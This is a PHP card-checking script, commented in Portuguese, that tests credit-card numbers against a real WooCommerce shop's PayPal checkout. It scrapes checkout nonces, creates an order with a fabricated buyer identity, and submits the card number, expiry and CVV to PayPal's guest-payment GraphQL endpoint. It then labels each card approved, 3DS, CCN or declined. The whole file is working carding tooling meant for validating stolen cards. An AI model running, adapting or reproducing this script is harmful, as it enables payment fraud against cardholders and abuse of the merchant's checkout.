<?php
error_reporting(0);
ignore_user_abort(true);
date_default_timezone_set('America/Sao_Paulo');

// ==================== FUNÇÕES AUXILIARES ====================
function getStr($string, $start, $end) {
    $str = explode($start, $string);
    if (isset($str[1])) {
        $str = explode($end, $str[1]);
        return $str[0];
    }
    return '';
}

function randomString($length = 15) {
    return substr(str_shuffle('abcdefghijklmnopqrstuvwxyz'), 0, $length);
}

function randomDigits($length = 4) {
    return substr(str_shuffle('0123456789'), 0, $length);
}

function generateFullName() {
    $firstNames = ["Ahmed", "Mohamed", "Sarah", "Omar", "Layla", "Youssef", "Nour", "Hannah", "Yara", "Khaled", "Sara", "Lina", "Hassan", "Amina"];
    $lastNames = ["Smith", "Johnson", "Williams", "Jones", "Brown", "Garcia", "Martinez", "Lopez", "Gonzalez", "Rodriguez", "Walker", "Young"];
    return $firstNames[array_rand($firstNames)] . ' ' . $lastNames[array_rand($lastNames)];
}

function generateAddress() {
    $cities = ["New York", "Los Angeles", "Chicago", "Houston", "Phoenix"];
    $states = ["NY", "CA", "IL", "TX", "AZ"];
    $streets = ["Main St", "Park Ave", "Oak St", "Cedar St", "Maple Ave"];
    $zipCodes = ["10001", "90001", "60601", "77001", "85001"];
    
    $city = $cities[array_rand($cities)];
    $state = $states[array_rand($states)];
    $streetAddress = rand(1, 999) . ' ' . $streets[array_rand($streets)];
    $zipCode = $zipCodes[array_rand($zipCodes)];
    
    return [$city, $state, $streetAddress, $zipCode];
}

function generateEmail() {
    return randomString(15) . randomDigits(4) . '@gmail.com';
}

function generatePhone() {
    return '303' . randomDigits(7);
}

function detectCardType($cc) {
    $first = substr($cc, 0, 1);
    if ($first == '4') return 'VISA';
    if ($first == '5') return 'MASTER_CARD';
    if ($first == '2') return 'MASTER_CARD';
    if ($first == '6') return 'DISCOVER';
    if ($first == '3') return 'AMEX';
    return 'VISA';
}

// ==================== VALIDAÇÃO DA LISTA ====================
if (!isset($_GET['lista']) || empty($_GET['lista'])) {
    die("❌ Reprovada | Lista vazia");
}

$lista = $_GET['lista'];
$lista = str_replace(" ", "|", $lista);
$lista = str_replace("%20", "|", $lista);
$lista = preg_replace('/[ -]+/', '-', $lista);
$lista = str_replace("/", "|", $lista);
$separar = explode("|", $lista);

if (count($separar) < 4) {
    die("❌ Reprovada | Formato inválido (use NÚMERO|MÊS|ANO|CVV)");
}

$cc = trim($separar[0]);
$mes = trim($separar[1]);
$ano = trim($separar[2]);
$cvv = trim($separar[3]);

// Ajustar mês e ano
if (strlen($mes) == 1) $mes = "0$mes";
if (strlen($ano) == 2) $ano = "20$ano";
if (strlen($ano) == 4) $ano = substr($ano, 2, 2); // extrai os dois últimos dígitos para o PayPal

// ==================== DADOS ALEATÓRIOS ====================
list($first_name, $last_name) = explode(' ', generateFullName(), 2);
list($city, $state, $street_address, $zip_code) = generateAddress();
$email = generateEmail();
$phone = generatePhone();
$card_type = detectCardType($cc);

$user_agent = 'Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/124.0.0.0 Mobile Safari/537.36';

// ==================== 1. ADICIONAR AO CARRINHO ====================
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://switchupcb.com/shop/i-buy/');
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, 'quantity=1&add-to-cart=4451');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
curl_setopt($ch, CURLOPT_HTTPHEADER, [
    'User-Agent: ' . $user_agent,
    'Content-Type: application/x-www-form-urlencoded',
    'Origin: https://switchupcb.com'
]);
$response = curl_exec($ch);
curl_close($ch);

// ==================== 2. IR PARA O CHECKOUT (OBTER NONCES) ====================
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://switchupcb.com/checkout/');
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
curl_setopt($ch, CURLOPT_HTTPHEADER, [
    'User-Agent: ' . $user_agent,
    'Referer: https://switchupcb.com/cart/'
]);
$html = curl_exec($ch);
curl_close($ch);

// Extrair nonces
$sec = getStr($html, 'update_order_review_nonce":"', '"');
$nonce = getStr($html, 'save_checkout_form.*?nonce":"', '"');
$check_nonce = getStr($html, 'name="woocommerce-process-checkout-nonce" value="', '"');
$create_nonce = getStr($html, 'create_order.*?nonce":"', '"');

if (!$sec || !$check_nonce || !$create_nonce) {
    die("❌ Reprovada | $cc|$mes|$ano|$cvv | Falha ao extrair nonces do checkout");
}

// ==================== 3. UPDATE ORDER REVIEW ====================
$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://switchupcb.com/?wc-ajax=update_order_review');
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, "security=$sec&payment_method=stripe&country=US&state=NY&postcode=10080&city=New+York&address=New+York");
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
curl_setopt($ch, CURLOPT_HTTPHEADER, [
    'User-Agent: ' . $user_agent,
    'Content-Type: application/x-www-form-urlencoded; charset=UTF-8',
    'X-Requested-With: XMLHttpRequest'
]);
curl_exec($ch);
curl_close($ch);

// ==================== 4. CRIAR ORDEM PAYPAL VIA WOOCOMMERCE ====================
$form_encoded = "billing_first_name=$first_name&billing_last_name=$last_name&billing_country=US&billing_address_1=$street_address&billing_city=$city&billing_state=$state&billing_postcode=$zip_code&billing_phone=$phone&billing_email=$email&payment_method=ppcp-gateway&terms=on&woocommerce-process-checkout-nonce=$check_nonce";

$payload = json_encode([
    'nonce' => $create_nonce,
    'payer' => null,
    'bn_code' => 'Woo_PPCP',
    'context' => 'checkout',
    'order_id' => '0',
    'payment_method' => 'ppcp-gateway',
    'funding_source' => 'card',
    'form_encoded' => $form_encoded,
    'createaccount' => false,
    'save_payment_method' => false
]);

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://switchupcb.com/?wc-ajax=ppc-create-order');
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $payload);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
curl_setopt($ch, CURLOPT_HTTPHEADER, [
    'User-Agent: ' . $user_agent,
    'Content-Type: application/json'
]);
$orderResponse = curl_exec($ch);
curl_close($ch);

$orderData = json_decode($orderResponse, true);
if (!isset($orderData['data']['id'])) {
    die("❌ Reprovada | $cc|$mes|$ano|$cvv | Falha ao criar ordem PayPal: " . substr($orderResponse, 0, 150));
}
$order_id = $orderData['data']['id'];

// ==================== 5. EXECUTAR PAGAMENTO VIA GRAPHQL ====================
$graphql_query = '
mutation payWithCard(
    $token: String!
    $card: CardInput!
    $firstName: String
    $lastName: String
    $billingAddress: AddressInput
    $email: String
    $currencyConversionType: CheckoutCurrencyConversionType
) {
    approveGuestPaymentWithCreditCard(
        token: $token
        card: $card
        firstName: $firstName
        lastName: $lastName
        email: $email
        billingAddress: $billingAddress
        currencyConversionType: $currencyConversionType
    ) {
        flags {
            is3DSecureRequired
        }
        cart {
            intent
            cartId
        }
        paymentContingencies {
            threeDomainSecure {
                status
                method
            }
        }
    }
}';

$variables = [
    'token' => $order_id,
    'card' => [
        'cardNumber' => $cc,
        'type' => $card_type,
        'expirationDate' => $mes . '/20' . $ano,
        'postalCode' => $zip_code,
        'securityCode' => $cvv
    ],
    'firstName' => $first_name,
    'lastName' => $last_name,
    'billingAddress' => [
        'givenName' => $first_name,
        'familyName' => $last_name,
        'line1' => $street_address,
        'city' => $city,
        'state' => $state,
        'postalCode' => $zip_code,
        'country' => 'US'
    ],
    'email' => $email,
    'currencyConversionType' => 'VENDOR'
];

$graphql_payload = json_encode([
    'query' => $graphql_query,
    'variables' => $variables,
    'operationName' => null
]);

$ch = curl_init();
curl_setopt($ch, CURLOPT_URL, 'https://www.paypal.com/graphql?fetch_credit_form_submit');
curl_setopt($ch, CURLOPT_POST, true);
curl_setopt($ch, CURLOPT_POSTFIELDS, $graphql_payload);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
curl_setopt($ch, CURLOPT_SSL_VERIFYHOST, false);
curl_setopt($ch, CURLOPT_TIMEOUT, 30);
curl_setopt($ch, CURLOPT_HTTPHEADER, [
    'User-Agent: ' . $user_agent,
    'Content-Type: application/json'
]);
$paypal_response = curl_exec($ch);
curl_close($ch);

// ==================== 6. ANALISAR RESPOSTA ====================
if (strpos($paypal_response, 'ADD_SHIPPING_ERROR') !== false ||
    strpos($paypal_response, '"status": "succeeded"') !== false ||
    strpos($paypal_response, 'Thank You For Donation') !== false ||
    strpos($paypal_response, 'Your payment has already been processed') !== false ||
    strpos($paypal_response, 'Success') !== false) {
    die("✅ Aprovada | $cc|$mes|$ano|$cvv | CHARGE $1 ✅");
}
elseif (strpos($paypal_response, 'is3DSecureRequired') !== false ||
        strpos($paypal_response, 'OTP') !== false ||
        strpos($paypal_response, 'threeDomainSecure') !== false) {
    die("✅ Aprovada | $cc|$mes|$ano|$cvv | APPROVED 3D [OTP] ✅");
}
elseif (strpos($paypal_response, 'INVALID_SECURITY_CODE') !== false) {
    die("✅ Aprovada | $cc|$mes|$ano|$cvv | CCN ✅");
}
elseif (strpos($paypal_response, 'EXISTING_ACCOUNT_RESTRICTED') !== false) {
    die("✅ Aprovada | $cc|$mes|$ano|$cvv | EXISTING_ACCOUNT_RESTRICTED 🌠");
}
elseif (strpos($paypal_response, 'INVALID_BILLING_ADDRESS') !== false) {
    die("✅ Aprovada | $cc|$mes|$ano|$cvv | INVALID_BILLING_ADDRESS ⚡");
}
elseif (strpos($paypal_response, 'CARD_DECLINED') !== false ||
        strpos($paypal_response, 'INSUFFICIENT_FUNDS') !== false ||
        strpos($paypal_response, 'EXPIRED_CARD') !== false ||
        strpos($paypal_response, 'INVALID_CARD') !== false ||
        strpos($paypal_response, 'DECLINED') !== false) {
    die("❌ Reprovada | $cc|$mes|$ano|$cvv | DECLINED ❌");
}
elseif (strpos($paypal_response, 'RATE_LIMIT_REACHED') !== false) {
    die("❌ Reprovada | $cc|$mes|$ano|$cvv | RATE_LIMIT_REACHED (aguarde alguns segundos)");
}
else {
    $error_msg = substr($paypal_response, 0, 150);
    die("❌ Reprovada | $cc|$mes|$ano|$cvv | Resposta desconhecida: $error_msg");
}
?>